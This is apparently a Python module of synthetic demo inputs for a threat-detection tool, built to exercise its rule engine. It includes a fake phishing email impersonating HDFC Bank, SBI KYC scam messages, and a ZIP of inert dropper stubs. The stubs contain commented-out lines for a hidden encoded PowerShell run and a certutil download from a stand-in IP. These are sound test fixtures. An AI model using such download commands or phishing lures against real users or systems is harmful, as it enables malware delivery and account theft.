"""Built-in DEMO samples. Inputs are synthetic and harmless; results come from the real rule
engine. Anything that would need a live feed is labelled as simulated."""
import io
import zipfile

SIM = "DEMO sample: the input is synthetic and no live threat feed was queried. Not real VirusTotal data."


def safe_pdf() -> tuple[bytes, str]:
    body = b"""%PDF-1.4
1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R >> endobj
4 0 obj << /Length 58 >> stream
BT /F1 18 Tf 72 760 Td (Quarterly security policy - internal) Tj ET
endstream endobj
trailer << /Root 1 0 R >>
%%EOF
"""
    return body, "Security_Policy_Q3.pdf"


def malicious_zip() -> tuple[bytes, str]:
    """Inert stand-ins that match known dropper patterns. Nothing here can execute."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("Invoice_2026_0913.pdf.exe", b"MZ\x90\x00" + b"\x00" * 60 + b"[ThreatShield demo stub - not a real program]")
        z.writestr("setup/run.vbs", b'Set s = CreateObject("WScript.Shell")\r\n\' demo stub: s.Run "powershell -nop -w hidden -enc AAAA"\r\n')
        z.writestr("setup/update.bat", b"REM demo stub\r\nREM certutil -urlcache -split -f http://203.0.113.47/p.bin p.bin\r\n")
        z.writestr("readme.txt", b"Open the invoice to view your payment details.\r\n")
    return buf.getvalue(), "document.zip"


PHISHING_URL = "http://secure-sbi-kyc-update.xyz/login/verify-account?session=8841&ref=otp"

PHISHING_EMAIL = b"""Return-Path: <bounce@mailer-7781.top>
Received: from mailer-7781.top (unknown [203.0.113.47]) by mx.example.in
Authentication-Results: mx.example.in; spf=fail smtp.mailfrom=mailer-7781.top; dkim=none; dmarc=fail header.from=hdfc-secure-alerts.com
From: "HDFC Bank Security" <alerts@hdfc-secure-alerts.com>
Reply-To: support.verify@gmail.com
To: customer@example.in
Subject: URGENT: Your account will be suspended within 24 hours
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="b1"

--b1
Content-Type: text/html; charset=utf-8

<p>Dear Customer,</p><p>We detected unusual activity on your account. Your account will be suspended
within 24 hours unless you verify your KYC details immediately.</p>
<p><a href="http://hdfc-netbanking.kyc-verify.click/login">https://netbanking.hdfcbank.com/verify</a></p>
<p>HDFC Bank Security Team</p>
--b1
Content-Type: application/octet-stream
Content-Disposition: attachment; filename="KYC_Form.pdf.exe"

ZGVtbyBzdHVi
--b1--
"""

SCAM_MESSAGE = ("Dear customer, your SBI account will be blocked today due to pending KYC. "
                "Click this link immediately to verify: http://sbi-kyc-update.top/verify "
                "Share the OTP you receive to complete verification. Call 9876500000 for help.")

SPAM_PHONE = "+91 14099 90001"

SAMPLES = {
    "safe_pdf": {"type": "file", "label": "Safe PDF"},
    "malicious_zip": {"type": "file", "label": "Malicious ZIP"},
    "phishing_url": {"type": "url", "label": "Phishing URL", "value": PHISHING_URL},
    "phishing_email": {"type": "email", "label": "Phishing email"},
    "scam_message": {"type": "message", "label": "Scam message", "value": SCAM_MESSAGE},
    "spam_phone": {"type": "phone", "label": "Spam phone number", "value": SPAM_PHONE},
}

HISTORY_URLS = [
    "https://www.google.com/search?q=soar", "https://github.com/wazuh/wazuh", "http://paypa1-account-verify.top/signin",
    "http://amaz0n-refund-center.click/claim", "https://docs.python.org/3/", "http://192.168.4.20:8080/admin/login",
    "https://bit.ly/3xYzAbc", "https://en.wikipedia.org/wiki/SOAR", "http://microsoft-office365.verify-login.icu/owa",
]
HISTORY_MESSAGES = [
    "Hi, are we still meeting at 5 today?",
    "Congratulations! You have won Rs 25,00,000 in the KBC lucky draw. Pay Rs 4,999 processing fee to claim: http://kbc-prize.top",
    "Your electricity connection will be disconnected tonight at 9:30 pm. Call officer 9123400000 immediately.",
    "Part time job: earn ₹5000 daily, like and subscribe YouTube videos. Telegram task, message now.",
    "Your OTP for login is 482913. Do not share it with anyone.",
    "Dear user your PAN card KYC is pending, update now http://incometax-kyc.xyz or account blocked",
]
HISTORY_PHONES = ["+91 14099 90001", "+225 23 00 00 00 42", "+91 22 2266 0000", "+1 800 642 7676", "+91 80000 00007", "+44 20 7946 0000"]
